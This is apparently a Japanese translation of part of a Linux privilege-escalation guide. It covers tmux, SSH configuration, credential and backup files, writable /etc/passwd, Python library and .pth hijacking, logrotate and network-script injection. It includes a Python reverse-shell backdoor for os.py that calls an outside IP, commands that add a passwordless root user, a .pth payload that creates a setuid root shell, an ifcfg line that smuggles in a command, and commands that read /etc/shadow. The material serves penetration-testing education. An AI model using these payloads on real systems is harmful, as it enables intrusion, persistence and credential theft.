**セッションに接続**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

例については、**HTB の Valentine ボックス**を確認してください。

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Debian OpenSSL の予測可能な PRNG - CVE-2008-0166

影響を受ける Debian または派生版の OpenSSL ビルドで、脆弱性があった過去の期間中に生成された鍵は、乱数が予測可能な可能性があります。ホストの現在のディストリビューションや、パッチ適用済みの OpenSSL バージョンだけでは、古い鍵がどのように生成されたかは判断できません。適切な過去のブラックリストと鍵の来歴を使って、**該当する鍵**を確認してください。Debian の[`ssh-vulnkey`マニュアル](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html)では、公開鍵と`authorized_keys`の確認方法が説明されており、[DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1)には OpenSSL の修正が記録されています。特権アカウントの`authorized_keys`にエントリがあっても、それに対応する秘密鍵を復元でき、かつ実効的な SSH ポリシーがそのアカウントでの鍵の使用を引き続き許可している場合に限り、権限昇格の手掛かりになります。弱い**ホスト**鍵自体はログイン認証情報ではありません。侵害された鍵を交換し、古い鍵の認証設定を削除してください。

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>SSH の注目すべき設定値

- **PasswordAuthentication：** パスワード認証を許可するかどうかを指定します。OpenSSH の上流版におけるデフォルトは`yes`ですが、ディストリビューションの設定で上書きされる場合があります。
- **PubkeyAuthentication：** 公開鍵認証を許可するかどうかを指定します。デフォルトは`yes`です。
- **PermitEmptyPasswords**：パスワード認証が許可されている場合、空のパスワード文字列を持つアカウントへのログインをサーバーが許可するかどうかを指定します。デフォルトは`no`です。

### <span class="translation-source-anchor" id="login-control-files"></span>ログイン制御ファイル

これらのファイルは、誰がどのようにログインできるかに影響します：

- **`/etc/nologin`**：存在する場合、root 以外のログインをブロックし、そのメッセージを表示します。
- **`/etc/securetty`**：root がログインできる場所を制限します（TTY の許可リスト）。
- **`/etc/motd`**：ログイン後に表示されるバナー（環境やメンテナンスの詳細が漏れる可能性があります）。

### <span class="translation-source-anchor" id="permitrootlogin"></span>rootログインを許可

ssh で root のログインを許可するかどうかを指定します。OpenSSH の上流版のデフォルトは `prohibit-password` ですが、ディストリビューションの設定で上書きされることがあります。指定可能な値：

- `yes`：root はパスワードと秘密鍵を使ってログインできます
- `without-password` または `prohibit-password`：root は秘密鍵を使った場合のみログインできます
- `forced-commands-only`：root は秘密鍵を使い、かつ commands オプションが指定されている場合のみログインできます
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>信頼された SSH ユーザー証明書認証局

`TrustedUserCAKeys` は、sshd が**ユーザー**証明書への署名を信頼する公開鍵を指定します。対応する CA 秘密鍵を低い権限のユーザーが読み取れる場合、誰が証明書を取得できるか、またどのアカウントプリンシパルとして認証できるかを確認してください。`AuthorizedPrincipalsFile` または `AuthorizedPrincipalsCommand` で受け入れる名前を制限できます。どちらも設定されていない場合、証明書には対象アカウント名が含まれている必要があります。`PermitRootLogin prohibit-password` は root のパスワード認証をブロックしますが、証明書認証は引き続き許可する場合があります。鍵のパスが露出しているだけでは、アクセスできる証拠にはなりません。公開鍵と秘密鍵のペア、実効的な `Match` ルール、アカウントポリシー、鍵のパスフレーズ、失効状態、受け入れられる署名アルゴリズムを確認してください。列挙結果に秘密鍵のバイト列を含めないでください。[OpenSSH サーバー設定マニュアル](https://man.openbsd.org/sshd_config#TrustedUserCAKeys)を参照してください。

権限委譲ルールにより、ユーザーが制限なしの[証明書署名ツール（`ssh-keygen -s` など）](https://man.openbsd.org/ssh-keygen#-s)を鍵所有者の権限で実行できる場合、そのユーザーが秘密 CA 鍵を**読み取れなくても**利用できることがあります。許可されたコマンドと引数を、署名者アカウントによる鍵へのアクセス、実効的な sshd 設定で信頼される公開 CA、対象アカウントで受け入れられるプリンシパル、証明書の有効期間、およびそのアカウントのログインポリシーと照合してください。委譲された署名コマンドや信頼された CA ファイルがあるだけでは、別のアカウントにアクセスできる証拠にはなりません。受動的な列挙中にテスト証明書へ署名しないでください。

アカウントごとに設定する別の CA 信頼経路については、[SSH 証明書のプリンシパル区切り文字の混同](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion)を参照してください。

### <span class="translation-source-anchor" id="authorizedkeysfile"></span>認証済み公開鍵ファイル

ユーザー認証に使用できる公開鍵を含むファイルを指定します。ホームディレクトリに置き換えられる `%h` などのトークンを含めることができます。**絶対パスを指定することも**（`/` で始まる）、**ユーザーのホームディレクトリからの相対パスを指定することも**できます。例：

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

この設定では、ユーザー「**testusername**」の**秘密**鍵を使ってログインしようとすると、ssh はその鍵の公開鍵を `/home/testusername/.ssh/authorized_keys` および `/home/testusername/access` にある鍵と照合します

### ForwardAgent/AllowAgentForwarding

SSH エージェント転送を使うと、パスフレーズなしの鍵をサーバー上に置かずに!、ローカルの SSH 鍵を**使用できます**。つまり、ssh で**ホストへ** **接続し**、そこから別のホストへ**接続できます**。**最初のホスト**にある**鍵**を**使って**。

このオプションは、次のように `$HOME/.ssh.config` に設定する必要があります。

```
Host example.com
  ForwardAgent yes
```

`Host` が `*` の場合、ユーザーが別のマシンに移動するたびに、そのホストが鍵にアクセスできる点に注意してください（これはセキュリティ上の問題です）。

`/etc/ssh_config` ファイルは、この**オプション**を**上書き**し、この設定を許可または禁止できます。\
`/etc/sshd_config` ファイルでは、キーワード `AllowAgentForwarding` を使って ssh-agent の転送を**許可**または**禁止**できます（既定では許可）。

環境内で Agent Forward が設定されている場合は、**権限昇格に悪用できる可能性がある**ため、次のページを確認してください。


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>興味深いファイル

### <span class="translation-source-anchor" id="profiles-files"></span>プロファイルファイル

`/etc/profile` ファイルと `/etc/profile.d/` 配下のファイルは、**ユーザーが新しいシェルを起動したときに実行されるスクリプト**です。したがって、これらのファイルのいずれかを**書き込みまたは変更できれば、権限を昇格できます**。

```bash
ls -l /etc/profile /etc/profile.d/
```

不審なプロファイルスクリプトが見つかった場合は、**機密情報**が含まれていないか確認してください。

### <span class="translation-source-anchor" id="passwdshadow-files"></span>passwd／shadow ファイル

OSによっては、`/etc/passwd` ファイルや `/etc/shadow` ファイルの名前が異なっていたり、バックアップが存在したりする場合があります。そのため、**それらをすべて見つけ**、ファイルを**読み取れるか確認して**、**ハッシュが含まれているか**調べることをお勧めします。

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

場合によっては、`/etc/passwd` ファイル（または同等のファイル）に**パスワードハッシュ**が含まれていることがあります。

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>書き込み可能な /etc/passwd

まず、次のいずれかのコマンドでパスワードを生成します。

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

次に、ユーザー `hacker` を追加し、生成したパスワードを設定します。

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

例: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

これで、`hacker:hacker` を使って `su` コマンドを実行できます。

または、次の行を使って、パスワードなしのダミーユーザーを追加できます。\
警告: マシンの現在のセキュリティが低下するおそれがあります。

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

注: BSD プラットフォームでは、`/etc/passwd` は `/etc/pwd.db` および `/etc/master.passwd` にあり、`/etc/shadow` は `/etc/spwd.db` に名前が変更されています。

**機密性の高いファイルに書き込めるか**確認してください。たとえば、**サービス設定ファイル**に書き込めますか？

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

たとえば、マシンで **Tomcat** サーバーが稼働しており、**/etc/systemd/ 内にある Tomcat サービス設定ファイルを変更できる**場合、次の行を変更できます。

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

次に Tomcat が起動したときに、バックドアが実行されます。

### <span class="translation-source-anchor" id="check-folders"></span>フォルダーを確認する

次のフォルダーには、バックアップや興味深い情報が含まれている可能性があります: **/tmp**、**/var/tmp**、**/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root**（最後のフォルダーはおそらく読み取れませんが、試してみてください）。

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>場所が不審なファイル／所有ファイル

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>直近数分以内に変更されたファイル

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>SQLiteデータベースファイル

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

読み取り可能なアプリケーションデータベースでは、テーブル名とカラム名を調べ、ユーザー名やパスワードハッシュが含まれていないか確認します。ハッシュの発見、そのパスワードの復元、ローカルアカウントでの再利用の立証は、それぞれ別の手順です。一般的な32文字の16進文字列だけでは、MD5やアカウントへのアクセスを推定できません。

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_history、.sudo_as_admin_successful、profile、bashrc、httpd.conf、.plan、.htpasswd、.git-credentials、.rhosts、hosts.equiv、Dockerfile、docker-compose.ymlファイル

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

読み取り可能なシェル履歴に`sudo`コマンドと、それに続く短いパスワードらしき行が含まれている場合は、前後の行を手作業で確認します。通常の`sudo`プロンプトに入力したパスワードはシェル履歴には保存されません。次の行は、誤ってシェルに入力された可能性があるだけで、有効なパスワードの証拠ではありません。`.sudo_as_admin_successful`マーカーが記録するのは過去の使用であり、現在の認可状況ではありません。

### <span class="translation-source-anchor" id="hidden-files"></span>隠しファイル

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**PATH内のスクリプト／バイナリ**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Webファイル**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**バックアップ**

バックアップディレクトリ内の読み取り可能なファイルだけでなく、**名前**に`backup`を含むファイルも調べます。不明瞭な名前や暗号化された拡張子のアーカイブでも、古いアプリケーションデータが見つかる場合があります。暗号化されたアーカイブは、情報が露出している可能性のある候補にすぎません。パスワードの復元、内容の確認、アプリケーションのハッシュの取得、そのパスワードがUnixアカウントで再利用されているかの確認は、それぞれ別の手順です。アーカイブ内のハッシュだけでは、ローカルログインが可能だとは判断できません。

読み取り可能な仮想マシンのバックアップも同様に確認する必要があります。VirtualBoxの`.vbox`構成ファイルから、接続されている`.vdi`イメージを特定でき、暗号化ディスクキーのメタデータが含まれていることもあります。[VirtualBoxのドキュメントによると、暗号化されたデータキーはVMの構成ファイルに保存されています](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html)。オフラインでディスクを確認するには、構成ファイルとイメージの両方にアクセスできる必要があります。ゲストボリュームには独自の[LUKS暗号化レイヤー](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc)が設定されている場合があり、別途キーが必要です。許可を得て復号した後でも、古いスクリプトや構成ファイルにパスワードが含まれている場合があります。その認証情報がホストアカウントで現在も有効であること、また実効`sudo`ポリシーで特権コマンドの実行が許可されていることを確認してから、ローカル権限昇格と判断してください。受動的な列挙の間は、イメージをコピー、復号、マウントせずに、パスと権限を調べてください。

読み取り可能なアーカイブを調べるときは、何かを展開する前にメンバー名を一覧表示してください。隠された認証ファイル、リカバリーコードのデータ、SSHキーが含まれている場合があり、稼働中のコピーが保護されていても見つかる可能性があります。ファイル名は手がかりにすぎません。内容とアカウントでの再利用の有無は、別途確認してください。

バックアップディレクトリ内では、特にroot所有のアーカイブやグループメンバーシップを通じてアクセス可能なものなど、**別のユーザーが所有する読み取り可能なアーカイブ**を優先して確認します。古いアーカイブには、稼働中のコピーが保護されていても、構成情報や認証シークレットが含まれている場合があります。[Backrest](https://garethgeorge.github.io/backrest/)のようなローカルバックアップUIでは、サービスの実効アカウントと、低い権限のユーザーがその構成を読み取れるか、またはUIに認証できるかを確認してください。その[フック](https://garethgeorge.github.io/backrest/docs/hooks)と[resticコマンドインターフェース](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto)は、デーモンのファイルおよびコマンド権限で動作する可能性があります。ループバックリスナーであることだけでは、影響の大きさは判断できません。Backrestの`passwordBcrypt`は、[認証コード](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go)内にあるBase64エンコードされたbcryptハッシュであり、平文のパスワードではありません。公開されたアーカイブやUIを権限境界と見なす前に、サービスの実行主体、利用可能な認証情報、関連するプランまたはリポジトリへのアクセスを確認してください。

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>パスワードを含む既知のファイル

[**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)のコードを確認してください。パスワードを含む可能性のある**複数のファイル**を検索します。\
同様の用途に使える**もう一つの興味深いツール**は、[**LaZagne**](https://github.com/AlessandroZ/LaZagne)です。Windows、Linux、Macのローカルコンピューターに保存された多数のパスワードを取得するためのオープンソースアプリケーションです。

`/etc/guacamole/guacamole.properties`が読み取り可能な場合は、`mysql-*`、`postgresql-*`、または`sqlserver-*`のデータベース接続設定を確認してください。アカウントにGuacamoleのJDBCテーブルを読み取る権限がある場合、`guacamole_connection_parameter`には、保存されたSSHの`username`、`password`、`private-key`、または`passphrase`の値が含まれている可能性があります。まず接続IDとパラメーター名を確認し、関連する行だけを調べてください。保存された値は、再利用可能な秘密情報ではなく、動的トークンや保管庫への参照である場合があります。[Guacamole JDBCスキーマ](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html)と[SSH接続パラメーター](https://guacamole.apache.org/doc/gug/configuring-guacamole.html)を参照してください。

[pswmパスワードマネージャー](https://github.com/Julynx/pswm#usage)は、既定で暗号化された保管庫を`~/.local/share/pswm/pswm`に保存します。別のユーザーの保管庫が見える場合は、その所有者と、自分のアカウントで実際に読み取れるかどうかを確認してください。保管庫のパスだけでは認証情報は分かりません。マスターパスワードの復旧、再利用可能なアカウントパスワードの発見、そのアカウントの権限確認は、それぞれ別の手順です。

[Passpieの既定のデータベース](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database)は`~/.passpie/`で、グループディレクトリ内に`.keys`キーチェーンと暗号化された`.pass`認証情報ファイルがあります。データベースディレクトリが見えるだけでは、手掛かりとなるパスが分かるにすぎません。鍵と関連する暗号化エントリーへのアクセス、必要なマスターパスフレーズ、復元した認証情報がより高い権限を持つアカウントのものかどうかを確認してください。Passpieは[カスタムのデータベースパス](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases)にも対応しているため、既定のパスだけですべてを網羅できるわけではありません。自動列挙では、認証情報をエクスポートしたり鍵の内容を表示したりせず、メタデータのみを一覧表示してください。

### <span class="translation-source-anchor" id="logs"></span>ログ

ログを読める場合は、**興味深い情報や機密情報**を見つけられる可能性があります。ログが奇妙であればあるほど、（おそらく）興味深いものになります。\
また、設定に問題のある（バックドアが仕込まれた？）**不適切な** **監査ログ**の中には、この記事で説明されているように、監査ログに**パスワードを記録**できてしまうものもあります。 [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

[**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group)グループに所属していると、**ログを読む**うえで非常に役立ちます。

### <span class="translation-source-anchor" id="shell-files"></span>シェルファイル

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>一般的な認証情報の検索／正規表現

また、「**password**」という単語が**名前**に含まれるファイルや、**内容**に含まれるファイルを確認し、ログ内のIPアドレスやメールアドレス、ハッシュの正規表現も確認してください。\
これらすべての方法をここで列挙するつもりはありませんが、興味があれば[**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh)が実行する最後のチェックを確認してください。

## <span class="translation-source-anchor" id="writable-files"></span>書き込み可能なファイル

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Pythonライブラリの乗っ取り

Pythonスクリプトが実行される**場所**が分かっていて、そのフォルダーに**書き込める**か、**Pythonライブラリを変更できる**場合は、OSライブラリを変更してバックドアを仕込めます（Pythonスクリプトが実行される場所に書き込めるなら、os.pyライブラリをコピーして貼り付けます）。

**ライブラリにバックドアを仕込む**には、os.pyライブラリの末尾に次の行を追加します（IPとPORTを変更してください）。

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>`.pth`ファイルは`site.addsitedir()`によって処理される

`site.addsitedir(DIR)`を`sys.path.append(DIR)`と同等のものとして扱わないでください。この関数は`DIR`内のすべての`*.pth`ファイルも処理します。`import`で始まり、その後にスペースまたはタブが続く行は、Pythonコードとして実行されます。パスを記した行は代わりにサイトディレクトリを基準に解決され、存在する場合にのみ追加されます。<sup>[[38]](#references)</sup>

sudoの実行が許可されたPythonプログラム、またはその他の特権付きPythonプログラムが、現在のユーザーまたはそのユーザーが所属するグループによって書き込み可能なディレクトリに対して`site.addsitedir()`を呼び出すと、権限昇格につながります。特権付きプログラムがインポートパスを設定する際、通常の処理が実行される前に`.pth`内のコードが実行されます。<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

実行可能な`.pth`の内容は1行に収める必要がありますが、セミコロンを使えば複数の文を記述できます。たとえば、root権限での実行経路からsetuid付きのBashコピーを作成できます。Bashの実効IDを維持するには、`-p`を付けて起動します。<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

`-S`オプションは、Pythonによる`site`の自動初期化を無効にするだけです。`site`を明示的にインポートして`site.addsitedir()`を呼び出すプログラムは保護されません。攻撃者が書き込み可能なディレクトリを特権付きインポートパスから削除し、ディレクトリとその`.pth`ファイルの所有者が特権管理者であり、書き込み可能なのもその管理者のみとなるようにしてください。<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>logrotateの悪用

特権付きの`logrotate`ジョブは、ローテーション中に低い権限のユーザーが置き換えたり、別の場所へリダイレクトしたりできるディレクトリ内のログを実際にローテーションすると、別ユーザーのファイルへの書き込み経路を生み出す可能性があります。ログが書き込み可能というだけでは、手掛かりにすぎません。実際に有効なルールと、その`create`、`olddir`、`su`ディレクティブ、スケジューラーの実効ユーザー、ログの親ディレクトリに対する書き込み権限と検索権限、さらにインストール済みのビルドとポリシーで保存先の変更が許可されるかを確認してください。スタートアップファイルへの書き込みがコマンド実行につながるには、後で特権付きシェルがそのファイルを読み込む必要もあります。ローテーションを発生させたり、競合状態を試みたりせずに、スケジュール、ルール、バージョン／パッケージ、パスのメタデータを調査してください。

> [!TIP]
> `3.18.0`やその他のバージョン文字列だけを、悪用可能性の境界として扱わないでください。[上流の変更履歴](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md)には、複数のリリースにわたるディレクトリとシンボリックリンクの強化が記録されており、ディストリビューションによっては修正がバックポートされている場合があります。[上流のマニュアル](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in)では、rootが非特権ユーザーの管理下にあるディレクトリ内のログをローテーションする場合、`su`を使うことを推奨しています。有効なルールと実際の動作を確認してください。

脆弱性の詳細については、こちらのページをご覧ください: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

この脆弱性は [**logrotten**](https://github.com/whotwagner/logrotten) を使って悪用できます。

この脆弱性は [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(nginx のログ)** と非常によく似ています。そのため、ログを変更できることがわかったら、そのログを誰が管理しているかを確認し、ログをシンボリックリンクに置き換えて権限を昇格できるか確認してください。

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/（CentOS/Red Hat）

**脆弱性の参照:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

権限の低いユーザーが `ifcfg-*` ファイルを作成または変更でき、**かつ**特権を持つネットワーク有効化処理がそのファイルを読み込む場合、これは調査の手掛かりになります。実際のファイルとディレクトリの権限、選択されたインターフェース、インストールされている `ifup`/`ifdown` の実装、およびそれを実行するユーザーを確認してください。ファイルに書き込み可能なだけでは、実行は発生しません。[Red Hat の RHEL 7 ネットワークガイド](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files)では、従来のネットワークスクリプトと NetworkManager が区別されています: 後者がそれ自体で前者を起動することはありません。[RHEL 8 のドキュメント](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking)には デフォルトの `ifup`/`ifdown` は NetworkManager を使用し、一方、オプションの従来型パッケージはシェルスクリプトを提供すると記載されています。

特権付きの従来型スクリプトを実際に使用しているシステムでは、`ifcfg-*` 内の `NAME=` のような、引用符で囲まれておらずシェルで読み込まれる代入文が、コード実行の境界を越える可能性があります。正確なパーサー、値、有効化経路を確認してください。ファイル名や NetworkManager の存在だけから、シェルによる解釈を推測しないでください。呼び出し元の入力を `ifcfg-*` ファイルに書き込み、その後、従来型の `ifup` を呼び出す sudo 許可済みラッパーは、呼び出し元がファイルを直接編集できない場合でも、この境界に至る別の経路になります。

例: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

（_Network と /bin/id の間に空白があることに注意してください_）

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init、init.d、systemd、rc.d**

`/etc/init.d` ディレクトリには、**スクリプト**が置かれています。これは、**古典的な Linux サービス管理システム**である System V init（SysVinit）用のものです。これらには、サービスを `start`、`stop`、`restart`、場合によっては `reload` するためのスクリプトが含まれています。これらは直接実行することも、`/etc/rc?.d/` にあるシンボリックリンクを通じて実行することもできます。Red Hat システムでは、`/etc/rc.d/init.d` も代替パスとして使われます。

一方、`/etc/init` は、Ubuntu が導入した新しい**サービス管理**システムである **Upstart** に関連付けられており、サービス管理タスクには設定ファイルを使用します。Upstart への移行後も、Upstart の互換性レイヤーにより、SysVinit スクリプトは Upstart の設定と併用されています。

**systemd** は、オンデマンドでのデーモン起動、自動マウント管理、システム状態のスナップショットなどの高度な機能を備えた、最新の初期化・サービス管理システムです。ディストリビューションのパッケージ用に `/usr/lib/systemd/`、管理者による変更用に `/etc/systemd/system/` という形でファイルを整理し、システム管理を効率化します。<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>その他のテクニック

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>NFS権限昇格


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>制限付きシェルからの脱出


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vManage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Androidルート化フレームワーク：マネージャーチャネルの悪用

Androidのルート化フレームワークは一般に、システムコールをフックして、ユーザー空間のマネージャーに特権カーネル機能を公開します。マネージャーの認証が弱い場合（例：FDの順序に基づく署名チェックや脆弱なパスワード方式）、ローカルアプリがマネージャーになりすまし、すでにルート化されたデバイスでroot権限に昇格できる可能性があります。詳しい情報と悪用の詳細はこちら：


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>正規表現ベースのexecを介したVMware Toolsサービス検出によるLPE（CWE-426）（CVE-2025-41244）

VMware Tools／Aria Operationsの正規表現駆動型サービス検出では、プロセスのコマンドラインからバイナリパスを抽出し、特権コンテキストで -v を付けて実行できます。緩いパターン（例：\Sを使用するもの）は、書き込み可能な場所に攻撃者が配置したリスナー（例：/tmp/httpd）に一致する可能性があり、rootとしての実行につながります（CWE-426 信頼できない検索パス）。<sup>[[27]](#references)</sup>

詳しい情報と、他の検出／監視スタックにも適用できる汎用パターンはこちら：

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>カーネルセキュリティ保護

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>ヘルプを表示

[静的インパケットバイナリ](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Linux／Unix権限昇格ツール

